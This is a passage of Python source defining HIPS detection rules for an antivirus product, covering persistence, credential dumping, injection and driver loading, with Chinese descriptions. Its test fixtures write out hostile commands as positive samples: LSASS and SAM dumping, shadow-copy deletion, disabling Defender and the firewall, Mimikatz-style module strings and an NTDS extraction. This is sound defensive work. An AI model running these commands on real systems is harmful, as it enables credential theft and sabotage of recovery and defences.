            expression=_registry_tamper_expr(
                key_pattern=r"*\Winlogon*",
                value_names=["Shell", "Userinit", "GinaDLL", "Taskman"],
                key_suffixes=[r"*\Winlogon\Shell", r"*\Winlogon\Userinit",
                              r"*\Winlogon\GinaDLL", r"*\Winlogon\Taskman"],
            ),
            folder="HIPS/持久化", tags=["hips", "persistence", "winlogon"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_reg_event(r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon|Shell")],
            negatives=[
                _reg_event(r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon|AutoAdminLogon"),
            ],
        ),
        _custom_rule(
            "pack_hips_reg_com_hkcu_hijack",
            "HKCU COM 服务组件劫持写入",
            "在 HKCU\\Software\\Classes\\CLSID 的 InprocServer32/LocalServer32 写入组件路径，通常用于无管理员权限的 COM 劫持持久化。",
            expression={"all": [
                {"field": "event.kind", "op": "eq", "value": "registry"},
                {"field": "event.action", "op": "in", "value": list(_REG_ACTIONS)},
                {"any": [
                    {"field": "registry.key", "op": "wildcard",
                     "value": r"HKCU\Software\Classes\CLSID\*\InprocServer32*"},
                    {"field": "registry.key", "op": "wildcard",
                     "value": r"HKCU\Software\Classes\CLSID\*\LocalServer32*"},
                ]},
            ]},
            folder="HIPS/持久化", tags=["hips", "persistence", "com"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_reg_event(
                r"HKCU\Software\Classes\CLSID\{11111111-1111-1111-1111-111111111111}\InprocServer32")],
            negatives=[
                _reg_event(
                    r"HKLM\Software\Classes\CLSID\{11111111-1111-1111-1111-111111111111}\InprocServer32"),
                _reg_event(
                    r"HKCU\Software\Classes\CLSID\{11111111-1111-1111-1111-111111111111}\VersionIndependentProgID"),
            ],
        ),
        _custom_rule(
            "pack_hips_reg_defender_tamper",
            "Defender 策略键篡改",
            "写入 Windows Defender 关闭类策略值或 Exclusions 排除项键；正常功能配置（如 PUAProtection）不命中。",
            expression=_registry_tamper_expr(
                key_pattern=r"*\Windows Defender*",
                value_names=["DisableAntiSpyware", "DisableAntiVirus", "DisableRealtimeMonitoring",
                             "DisableBehaviorMonitoring", "DisableIOAVProtection", "DisableScriptScanning"],
                key_suffixes=[r"*\Windows Defender\DisableAnti*", r"*\Windows Defender\Exclusions*"],
                extra_any=[{"field": "registry.key", "op": "wildcard",
                            "value": r"*\Windows Defender\Exclusions\*"}],
            ),
            folder="HIPS/持久化", tags=["hips", "persistence", "defender"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_reg_event(r"HKLM\Software\Policies\Microsoft\Windows Defender|DisableAntiSpyware")],
            negatives=[
                _reg_event(r"HKLM\Software\Policies\Microsoft\Windows Defender|PUAProtection"),
            ],
        ),
        _custom_rule(
            "pack_hips_task_user_writable",
            "计划任务指向临时/公共可写目录",
            "Guard 计划任务观察事件中，任务可执行文件位于 Temp、Users\\Public 或 Downloads，常用于释放后持久化。",
            expression={"all": [
                {"field": "event.kind", "op": "eq", "value": "task"},
                {"field": "event.action", "op": "in", "value": ["observed", "created", "set"]},
                {"any": [
                    {"field": "target.path", "op": "wildcard", "value": r"*\Temp\*"},
                    {"field": "target.path", "op": "wildcard", "value": r"*\Users\Public\*"},
                    {"field": "target.path", "op": "wildcard", "value": r"*\Downloads\*"},
                ]},
            ]},
            folder="HIPS/持久化", tags=["hips", "persistence", "task"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[{"kind": "task", "action": "observed",
                        "path": r"C:\Users\Public\Temp\updater.exe", "task": "Updater"}],
            negatives=[{"kind": "task", "action": "observed",
                        "path": r"C:\Windows\System32\cleanmgr.exe", "task": "Cleanup"}],
        ),
        _custom_rule(
            "pack_hips_service_image_userdir",
            "服务/驱动 ImagePath 指向用户可写目录",
            "Guard 服务事件 detail 中 ImagePath 变更指向 Temp/Users\\Public/AppData/Downloads，覆盖无签名服务持久化与驱动落地。",
            expression={"all": [
                {"field": "event.kind", "op": "in", "value": ["service", "registry"]},
                {"field": "event.action", "op": "in", "value": ["observed", "set", "create", "modify"]},
                {"field": "detail", "op": "regex",
                 "value": r"(?is)(?:imagepath|service_dll).{0,240}(?:\\temp\\|\\users\\public\\|\\appdata\\|\\downloads\\|%temp%|%appdata%)"},
            ]},
            folder="HIPS/持久化", tags=["hips", "persistence", "service"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[{"kind": "service", "action": "observed", "path": "evil",
                        "detail": r"服务/驱动配置变化：evil [ImagePath]（∅ → C:\Users\Public\Temp\evil.exe）"}],
            negatives=[{"kind": "service", "action": "observed", "path": "vendor",
                        "detail": r"服务/驱动配置变化：vendor [ImagePath]（∅ → C:\Program Files\Vendor\agent.exe）"}],
        ),
        _custom_rule(
            "pack_hips_autostart_user_writable",
            "自启动项命令位于用户可写目录",
            "Guard 自启动项事件 entry.command 指向 Temp、Users\\Public、Downloads，或在 AppData 下执行脚本扩展名（bat/cmd/ps1/vbs/hta/scr）；AppData/Program Files 正常应用程序不命中。",
            expression={"all": [
                {"field": "event.kind", "op": "eq", "value": "autostart"},
                {"field": "event.action", "op": "in", "value": ["observed", "added", "modified"]},
                {"field": "entry.command", "op": "regex",
                 "value": (r"(?i)(?:\\temp\\|\\users\\public\\|\\downloads\\|%temp%|"
                           r"\\appdata\\[^\"\r\n]*\.(?:bat|cmd|ps1|vbs|vbe|jse|hta|scr)\b)")},
            ]},
            folder="HIPS/持久化", tags=["hips", "persistence", "autostart"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[
                {"kind": "autostart", "action": "observed",
                 "path": r"C:\Users\Public\Temp\upd.exe",
                 "entry": {"kind": "reg", "key": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                           "name": "Updater", "command": r"C:\Users\Public\Temp\upd.exe -silent"}},
                {"kind": "autostart", "action": "observed",
                 "path": r"C:\Users\alice\AppData\Roaming\script.vbs",
                 "entry": {"kind": "startup_file", "key": "Startup",
                           "name": "script.vbs", "command": r"C:\Users\alice\AppData\Roaming\script.vbs"}},
            ],
            negatives=[
                {"kind": "autostart", "action": "observed",
                 "path": r"C:\Program Files\Vendor\app.exe",
                 "entry": {"kind": "reg", "key": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                           "name": "Vendor", "command": r"\"C:\Program Files\Vendor\app.exe\" --startup"}},
                {"kind": "autostart", "action": "observed",
                 "path": r"C:\Users\alice\AppData\Local\Discord\Update.exe",
                 "entry": {"kind": "reg", "key": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                           "name": "Discord", "command": r"C:\Users\alice\AppData\Local\Discord\Update.exe --processStart Discord.exe"}},
            ],
        ),
        _custom_rule(
            "pack_hips_startup_dir_observed",
            "启动文件夹出现可执行文件",
            "Guard 启动目录观察事件中，Startup 目录出现 exe/bat/cmd/ps1/vbs/js/hta/scr 等可执行扩展名；常见合法快捷方式 .lnk 与普通文档不命中。",
            expression={"all": [
                {"field": "event.kind", "op": "eq", "value": "autostart"},
                {"field": "event.action", "op": "in", "value": ["observed", "created", "write"]},
                {"field": "target.path", "op": "wildcard", "value": r"*\Start Menu\Programs\Startup\*"},
                {"field": "file.ext", "op": "in",
                 "value": [".exe", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".hta", ".scr"]},
            ]},
            folder="HIPS/持久化", tags=["hips", "persistence", "startup"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[{"kind": "autostart", "action": "observed",
                        "path": r"C:\Users\Public\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\upd.bat"}],
            negatives=[
                {"kind": "autostart", "action": "observed",
                 "path": r"C:\Users\Public\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\readme.txt"},
                {"kind": "autostart", "action": "observed",
                 "path": (r"C:\Users\Public\AppData\Roaming\Microsoft\Windows"
                          r"\Start Menu\Programs\Startup\OneDrive.lnk")},
            ],
        ),
        _custom_rule(
            "pack_hips_reg_winlogon_notify",
            "Winlogon Notify 登录通知扩展写入",
            "写入 Winlogon\\Notify 子键或其 DllName，登录时由 Winlogon 加载通知 DLL；Winlogon 普通值不命中。",
            expression={"all": [
                {"field": "event.kind", "op": "eq", "value": "registry"},
                {"field": "event.action", "op": "in", "value": list(_REG_ACTIONS)},
                {"field": "registry.key", "op": "wildcard", "value": r"*\Winlogon\Notify\*"},
            ]},
            folder="HIPS/持久化", tags=["hips", "persistence", "winlogon"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_reg_event(
                r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\evil|DllName")],
            negatives=[
                _reg_event(r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon|AutoAdminLogon"),
            ],
        ),
        _custom_rule(
            "pack_hips_reg_lsa_packages",
            "LSA 安全包列表篡改",
            "修改 LSA 的 Security Packages、Authentication Packages 或 Notification Packages，可能加载恶意认证/通知模块；普通 LSA 配置值不命中。",
            expression=_registry_tamper_expr(
                key_pattern=r"*\Control\Lsa*",
                value_names=["Security Packages", "Authentication Packages", "Notification Packages"],
                key_suffixes=[r"*\Lsa\Security Packages", r"*\Lsa\Authentication Packages",
                              r"*\Lsa\Notification Packages"],
            ),
            folder="HIPS/持久化", tags=["hips", "persistence", "lsa"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_reg_event(r"HKLM\System\CurrentControlSet\Control\Lsa|Security Packages")],
            negatives=[_reg_event(r"HKLM\System\CurrentControlSet\Control\Lsa|LmCompatibilityLevel")],
        ),
        _cmd_rule(
            "pack_hips_bits_notify_cmdline",
            "BITS 任务完成通知命令",
            "bitsadmin 使用 /setnotifycmdline 配置任务完成后的命令行，常被用于延迟执行载荷；仅列出任务不命中。",
            processes=["*bitsadmin.exe", * _SCRIPT_HOSTS],
            pattern=r"(?i)/setnotifycmdline\b",
            folder="HIPS/持久化", tags=["hips", "persistence", "bits"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_proc_event(r"bitsadmin.exe /setnotifycmdline Updater powershell.exe -enc SQBFAFgA",
                                   r"C:\Windows\System32\bitsadmin.exe")],
            negatives=[_proc_event(r"bitsadmin.exe /list /allusers",
                                   r"C:\Windows\System32\bitsadmin.exe")],
        ),
    ],
}

# ---------------------------------------------------------------------------
# 四、DreamAV HIPS·凭据、备份与安全策略（原创）
# ---------------------------------------------------------------------------

_CREDENTIAL_PACK: dict[str, Any] = {
    "id": "pack_hips_credentials",
    "name": "HIPS·凭据与系统完整性",
    "category": "HIPS/凭据与完整性",
    "description": "覆盖 LSASS 转储、SAM/SYSTEM/SECURITY 注册表配置单元导出、卷影备份删除、启动恢复策略篡改、事件日志清理、防火墙/Defender 关闭与系统 ACL 破坏。",
    "rules": [
        _cmd_rule(
            "pack_hips_lsass_minidump",
            "LSASS 凭据转储命令",
            "procdump/comsvcs MiniDump 或命令行直接把 lsass.exe 写入 .dmp 文件，属于典型凭据窃取行为。",
            processes=["*procdump.exe", "*procdump64.exe", * _PS_PROCESSES, "*cmd.exe", "*rundll32.exe"],
            pattern=(r"(?i)(?:\bprocdump(?:64)?(?:\.exe)?\b.{0,180}\blsass(?:\.exe)?\b|"
                     r"\bcomsvcs\.dll\b.{0,120}\b(?:minidump|minidumpfull)\b|"
                     r"\blsass(?:\.exe)?\b.{0,120}\.dmp\b)"),
            folder="HIPS/凭据与完整性", tags=["hips", "credential", "lsass"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"procdump.exe -ma lsass.exe C:\Temp\lsass.dmp",
                                   r"C:\Tools\procdump.exe")],
            negatives=[
                _proc_event(r"procdump.exe -ma notepad.exe C:\Temp\notepad.dmp",
                            r"C:\Tools\procdump.exe"),
                _proc_event(r"powershell.exe Get-Process lsass",
                            r"C:\Windows\System32\powershell.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_credential_hive_export",
            "SAM/SYSTEM 注册表配置单元导出",
            "reg save 导出 HKLM\\SAM、SYSTEM、SECURITY 或 NTDS 相关配置单元；普通 HKCU 软件配置导出不命中。",
            processes=["*reg.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)\breg(?:\.exe)?\s+save\b.{0,160}"
                     r"\b(?:hklm\\(?:sam|system|security|bcd00000000)|ntds)\b"),
            folder="HIPS/凭据与完整性", tags=["hips", "credential", "registry"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"reg.exe save HKLM\SAM C:\Temp\sam.hiv",
                                   r"C:\Windows\System32\reg.exe")],
            negatives=[_proc_event(r"reg.exe save HKCU\Software\Vendor C:\Temp\app.hiv",
                                   r"C:\Windows\System32\reg.exe")],
        ),
        _cmd_rule(
            "pack_hips_shadow_copy_delete",
            "删除卷影副本或系统备份",
            "vssadmin 删除 shadows、wmic 删除 shadowcopy 或 wbadmin 删除备份/备份编录，常见于勒索软件破坏恢复点。",
            processes=["*vssadmin.exe", "*wmic.exe", "*wbadmin.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)(?:\bvssadmin(?:\.exe)?\b.{0,120}\bdelete\s+shadows\b|"
                     r"\bwmic(?:\.exe)?\b.{0,140}\bshadowcopy\b.{0,80}\bdelete\b|"
                     r"\bwbadmin(?:\.exe)?\b.{0,120}\bdelete\s+(?:backup|catalog|systemstatebackup)\b)"),
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "backup"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"vssadmin.exe Delete Shadows /All /Quiet",
                                   r"C:\Windows\System32\vssadmin.exe")],
            negatives=[
                _proc_event(r"vssadmin.exe list shadows", r"C:\Windows\System32\vssadmin.exe"),
                _proc_event(r"wbadmin.exe get versions", r"C:\Windows\System32\wbadmin.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_boot_recovery_tamper",
            "启动恢复策略篡改",
            "bcdedit 关闭恢复环境、忽略启动失败或强制安全启动模式，常见于勒索软件阻止系统恢复。",
            processes=["*bcdedit.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)\bbcdedit(?:\.exe)?\b.{0,220}\b(?:recoveryenabled\s+no|"
                     r"bootstatuspolicy\s+ignoreallfailures|safeboot\s+(?:minimal|network))\b"),
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "boot"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"bcdedit.exe /set {default} recoveryenabled no",
                                   r"C:\Windows\System32\bcdedit.exe")],
            negatives=[_proc_event(r"bcdedit.exe /enum", r"C:\Windows\System32\bcdedit.exe")],
        ),
        _cmd_rule(
            "pack_hips_eventlog_audit_clear",
            "清空事件日志或审核策略",
            "wevtutil 清理日志、Clear-EventLog 实际调用（带日志名参数）或 auditpol /clear 清除审核策略；Get-Help Clear-EventLog 查询不命中。",
            processes=["*wevtutil.exe", "*auditpol.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)(?:\bwevtutil(?:\.exe)?\s+(?:cl|clear-log)\b|"
                     r"\bclear-eventlog\s+(?:-(?:logname|computername|cn)\b|['\"]?[a-z])|"
                     r"\bauditpol(?:\.exe)?\s+/(?:clear|remove)\b)"),
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "anti-forensics"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[
                _proc_event(r"wevtutil.exe cl System", r"C:\Windows\System32\wevtutil.exe"),
                _proc_event(r"powershell.exe -Command Clear-EventLog -LogName System",
                            r"C:\Windows\System32\powershell.exe"),
            ],
            negatives=[
                _proc_event(r"wevtutil.exe qe System /c:2", r"C:\Windows\System32\wevtutil.exe"),
                _proc_event(r"auditpol.exe /get /category:*", r"C:\Windows\System32\auditpol.exe"),
                _proc_event(r"powershell.exe -Command Get-Help Clear-EventLog",
                            r"C:\Windows\System32\powershell.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_firewall_policy_disable",
            "关闭 Windows 防火墙",
            "netsh advfirewall/firewall 将状态设为 off/opmode disable，或 Set-NetFirewallProfile -Enabled False。",
            processes=["*netsh.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)(?:netsh(?:\.exe)?\b.{0,180}\b(?:advfirewall|firewall)\b.{0,120}"
                     r"\b(?:state\s+off|opmode\s+disable)\b|"
                     r"set-netfirewallprofile\b.{0,180}-enabled\s+\$?false\b)"),
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "firewall"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"netsh.exe advfirewall set allprofiles state off",
                                   r"C:\Windows\System32\netsh.exe")],
            negatives=[_proc_event(r"netsh.exe advfirewall show allprofiles",
                                   r"C:\Windows\System32\netsh.exe")],
        ),
        _cmd_rule(
            "pack_hips_defender_policy_disable",
            "关闭或排除 Defender 防护",
            "Set-MpPreference 关闭实时/行为/脚本/IOAV 防护或添加排除项，Add-MpPreference 写入排除配置。",
            processes=["*powershell.exe", "*pwsh.exe", "*cmd.exe"],
            pattern=(r"(?i)(?:set-mppreference\b[^;|\n]{0,140}-disable(?:realtimemonitoring|"
                     r"behaviormonitoring|ioavprotection|scriptscanning)(?:\s+|:\s*)[\"']?(?:\$?true|1)\b|"
                     r"(?:set|add)-mppreference\b[^;|\n]{0,140}-exclusion(?:path|process|extension)\b)"),
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "defender"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"powershell.exe -Command \"Set-MpPreference -DisableRealtimeMonitoring $true\"",
                                   r"C:\Windows\System32\powershell.exe")],
            negatives=[_proc_event(r"powershell.exe -Command Get-MpPreference",
                                   r"C:\Windows\System32\powershell.exe")],
        ),
        _cmd_rule(
            "pack_hips_defender_service_tamper",
            "停止 Defender 服务或改其注册表",
            "sc/net 停止 windefend 服务，或 reg add/delete 修改 Windows Defender 注册表键。",
            processes=["*cmd.exe", "*sc.exe", "*net.exe", "*reg.exe", * _PS_PROCESSES],
            pattern=(r'''(?i)(?:\b(?:sc|net)(?:\.exe)?["']?\s+stop\s+["']?windefend\b|'''
                     r'''\bsc(?:\.exe)?["']?\s+config\s+["']?windefend\b[^;|\n]{0,100}\bstart=\s*["']?disabled\b|'''
                     r'''\breg(?:\.exe)?["']?\s+(?:add|delete)\b.{0,120}\\windows defender\b)'''),
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "defender"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"sc.exe stop windefend", r"C:\Windows\System32\sc.exe")],
            negatives=[
                _proc_event(r"sc.exe query windefend", r"C:\Windows\System32\sc.exe"),
                _proc_event(r"reg.exe query HKLM\Software\Microsoft\Windows Defender",
                            r"C:\Windows\System32\reg.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_system_acl_tamper",
            "破坏系统目录 ACL 或接管所有权",
            "icacls 对 C:\\Windows/System32 执行 deny/reset，或 takeown /f 指向 Windows 目录；普通用户目录授权不命中。",
            processes=["*icacls.exe", "*takeown.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)(?:\bicacls(?:\.exe)?\b.{0,200}\b(?:c:\\windows|%windir%|\\system32)\b"
                     r".{0,120}/(?:deny|reset)\b|"
                     r"\btakeown(?:\.exe)?\b.{0,160}/f\s+\"?c:\\windows)"),
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "acl"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_proc_event(r"icacls.exe C:\Windows\System32\drivers /deny Everyone:F",
                                   r"C:\Windows\System32\icacls.exe")],
            negatives=[
                _proc_event(r"icacls.exe C:\Users\Public\docs /grant me:F",
                            r"C:\Windows\System32\icacls.exe"),
                _proc_event(r"takeown.exe /f C:\Users\Public\notes.txt",
                            r"C:\Windows\System32\takeown.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_ntdsutil_extract",
            "NTDS.dit 凭据提取命令",
            "ntdsutil 使用 ifm、create full 或 install from media 导出域数据库副本，常见于域控凭据窃取；帮助查询不命中。",
            processes=["*ntdsutil.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)\bntdsutil(?:\.exe)?\b.{0,200}"
                     r"\b(?:ifm|create\s+full|install\s+from\s+media)\b"),
            folder="HIPS/凭据与完整性", tags=["hips", "credential", "ntds"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r"ntdsutil.exe ac i ntds ifm create full C:\Temp\ntds quit",
                r"C:\Windows\System32\ntdsutil.exe")],
            negatives=[
                _proc_event(r"ntdsutil.exe /?", r"C:\Windows\System32\ntdsutil.exe"),
                _proc_event(r"ntdsutil.exe ac i ntds info quit",
                            r"C:\Windows\System32\ntdsutil.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_fsutil_usn_delete",
            "删除 NTFS USN 变更日志",
            "fsutil usn deletejournal 删除卷 USN 日志，常见于反取证/清除文件变更痕迹；queryjournal 查询不命中。",
            processes=["*fsutil.exe", * _SCRIPT_HOSTS],
            pattern=r"(?i)\bfsutil(?:\.exe)?\s+usn\s+deletejournal\b",
            folder="HIPS/凭据与完整性", tags=["hips", "integrity", "anti-forensics"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_proc_event(r"fsutil.exe usn deletejournal /d C:",
                                   r"C:\Windows\System32\fsutil.exe")],
            negatives=[_proc_event(r"fsutil.exe usn queryjournal C:",
                                   r"C:\Windows\System32\fsutil.exe")],
        ),
        _custom_rule(
            "pack_hips_credential_tool_tokens",
            "凭据窃取命令模块特征",
            "任意进程命令行出现 sekurlsa::logonpasswords/wdigest、lsadump::dcsync/sam/secrets、kerberos::golden/silver/ptt 等凭据操作模块标识。",
            expression={"all": [
                {"field": "event.kind", "op": "in", "value": ["process", "behavior"]},
                {"field": "process.cmdline", "op": "regex",
                 "value": (r"(?i)\b(?:sekurlsa::(?:logonpasswords|wdigest|kerberos|msv|tspkg|dpapi)|"
                           r"lsadump::(?:dcsync|lsa|sam|secrets)|kerberos::(?:golden|silver|ptt)|"
                           r"vault::cred|token::elevate|crypto::capi)\b")},
            ]},
            folder="HIPS/凭据与完整性", tags=["hips", "credential", "tokens"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"diag.exe sekurlsa::logonpasswords exit",
                                   r"C:\Tools\diag.exe")],
            negatives=[
                _proc_event(r"powershell.exe -NoProfile -Command Get-Process",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"diag.exe /? tokens", r"C:\Tools\diag.exe"),
            ],
        ),
    ],
}

# ---------------------------------------------------------------------------
# 五、DreamAV HIPS·注入与内存（原创）
# ---------------------------------------------------------------------------

_INJECTION_PACK: dict[str, Any] = {
    "id": "pack_hips_injection",
    "name": "HIPS·进程注入与 WMI 订阅",
    "category": "HIPS/注入",
    "description": "识别用户可写目录中的 rundll32/regsvr32 模块加载、脚本宿主调用进程注入 API，以及 WMI 永久事件订阅；默认观测/通知。",
    "rules": [
        _cmd_rule(
            "pack_hips_userdir_dll_exec",
            "rundll32/regsvr32 加载用户目录模块",
            "rundll32/regsvr32 命令行引用 AppData、Temp、Users\\Public 或 Downloads 下的 DLL/OCX/CPL/SCT/PS1，常见于 DLL 侧加载与反射执行。",
            processes=["*rundll32.exe", "*regsvr32.exe"],
            pattern=(r"(?i)(?:\\appdata\\|\\temp\\|\\users\\public\\|\\downloads\\|%temp%|%appdata%)"
                     r"[^\"\r\n]{0,200}\.(?:dll|ocx|cpl|sct|ps1)\b"),
            folder="HIPS/注入", tags=["hips", "injection", "dll"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"rundll32.exe C:\Users\Public\Temp\stage.dll,Entry",
                                   r"C:\Windows\System32\rundll32.exe")],
            negatives=[_proc_event(r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL",
                                   r"C:\Windows\System32\rundll32.exe")],
        ),
        _cmd_rule(
            "pack_hips_injection_api_tokens",
            "脚本宿主调用进程注入 API",
            "PowerShell/Pwsh/WScript/CScript 命令行出现 VirtualAllocEx、WriteProcessMemory、CreateRemoteThread、QueueUserAPC、NtUnmapViewOfSection、SetThreadContext 等注入 API 标识；普通运维命令不命中。",
            processes=["*powershell.exe", "*pwsh.exe", "*wscript.exe", "*cscript.exe"],
            pattern=(r"(?i)\b(?:VirtualAllocEx|WriteProcessMemory|CreateRemoteThread(?:Ex)?|"
                     r"QueueUserAPC|NtUnmapViewOfSection|NtMapViewOfSection|SetThreadContext|"
                     r"GetThreadContext)\b"),
            folder="HIPS/注入", tags=["hips", "injection", "api"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r"powershell -nop -c \"$k=Add-Type ... VirtualAllocEx ... WriteProcessMemory ... CreateRemoteThread\"",
                r"C:\Windows\System32\powershell.exe")],
            negatives=[
                _proc_event(r"powershell.exe -NoProfile -Command Get-Process",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"windbg.exe -c \"bp WriteProcessMemory\"",
                            r"C:\Program Files\Windows Kits\Debuggers\windbg.exe"),
                _proc_event(r"powershell.exe -NoProfile -Command Get-Service Spooler",
                            r"C:\Windows\System32\powershell.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_wmi_event_subscription",
            "WMI 永久事件订阅持久化",
            "命令行同时出现 __EventFilter/CommandLineEventConsumer/ActiveScriptEventConsumer/__FilterToConsumerBinding 与 create/Register-WmiEvent/Set-WmiInstance/New-CimInstance 等创建动作；仅查询/读取订阅不命中。",
            processes=["*powershell.exe", "*pwsh.exe", "*wmic.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)(?:__EventFilter|CommandLineEventConsumer|"
                     r"ActiveScriptEventConsumer|__FilterToConsumerBinding)"),
            extra_conditions=[
                {"field": "process.cmdline", "op": "regex",
                 "value": (r"(?i)(?:create|register-wmievent|register-cimindicationevent|"
                           r"set-wmiinstance|new-ciminstance)\b")},
            ],
            folder="HIPS/注入", tags=["hips", "persistence", "wmi"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[
                _proc_event(
                    r"wmic.exe /namespace:\\root\subscription path __EventFilter create Name=Updater",
                    r"C:\Windows\System32\wbem\wmic.exe"),
                _proc_event(
                    r"powershell.exe -Command Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments @{Name='Updater'}",
                    r"C:\Windows\System32\powershell.exe"),
            ],
            negatives=[
                _proc_event(r"powershell.exe -Command Get-CimInstance Win32_OperatingSystem",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(
                    r"powershell.exe -Command Get-WmiObject -Namespace root\subscription -Class __EventFilter",
                    r"C:\Windows\System32\powershell.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_reflective_assembly_load",
            "PowerShell 反射加载程序集",
            "PowerShell/Pwsh 通过 [Reflection.Assembly]::Load 加载由 Base64、WebClient 或下载字符串提供的程序集；LoadWithPartialName 普通脚本不命中。",
            processes=_PS_PROCESSES,
            pattern=r"(?i)\[(?:System\.)?Reflection\.Assembly\]::Load\s*\(",
            extra_conditions=[
                {"field": "process.cmdline", "op": "regex",
                 "value": (r"(?i)(?:FromBase64String|DownloadString|DownloadData|"
                           r"Net\.WebClient|Load\s*\(\s*\[Convert\])")},
            ],
            folder="HIPS/注入", tags=["hips", "injection", "assembly"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r"powershell.exe -Command [Reflection.Assembly]::Load([Convert]::FromBase64String('SQBFAFgA'))",
                r"C:\Windows\System32\powershell.exe")],
            negatives=[
                _proc_event(r"powershell.exe -Command [Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms')",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"powershell.exe -NoProfile -Command Get-Date",
                            r"C:\Windows\System32\powershell.exe"),
            ],
        ),
    ],
}

# ---------------------------------------------------------------------------
# 六、DreamAV HIPS·边界与驱动（原创）
# ---------------------------------------------------------------------------

_BOUNDARY_PACK: dict[str, Any] = {
    "id": "pack_hips_boundary",
    "name": "HIPS·边界与驱动",
    "category": "HIPS/边界",
    "description": "覆盖用户可写目录驱动加载、UNC/远程模块加载与 netsh 端口代理转发；默认观测/通知。",
    "rules": [
        _custom_rule(
            "pack_hips_driver_userdir_load",
            "用户可写目录驱动加载",
            "驱动加载事件目标位于 Temp、Users\\Public、AppData 或 Downloads 下的 .sys 文件；系统驱动目录不命中。",
            expression={"all": [
                {"field": "event.kind", "op": "in", "value": ["driver", "process", "image", "file"]},
                {"any": [
                    {"field": "target.path", "op": "wildcard", "value": r"*\Temp\*.sys"},
                    {"field": "target.path", "op": "wildcard", "value": r"*\Users\Public\*.sys"},
                    {"field": "target.path", "op": "wildcard", "value": r"*\AppData\*.sys"},
                    {"field": "target.path", "op": "wildcard", "value": r"*\Downloads\*.sys"},
                ]},
            ]},
            folder="HIPS/边界", tags=["hips", "driver", "boundary"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_driver_event(r"C:\Users\Public\AppData\Local\Temp\helper.sys")],
            negatives=[_driver_event(r"C:\Windows\System32\drivers\disk.sys")],
        ),
        _cmd_rule(
            "pack_hips_unc_module_load",
            "LOLBin 从 UNC/远程加载模块",
            "rundll32/regsvr32/mshta/wscript/cscript 命令行引用 UNC 共享或 HTTP(S) 地址，常见于内网横向与远程投放。",
            processes=["*rundll32.exe", "*regsvr32.exe", "*mshta.exe", "*wscript.exe", "*cscript.exe"],
            pattern=r"(?i)(?:\\\\[a-z0-9_.-]+\\[^\s\"']*|https?://)",
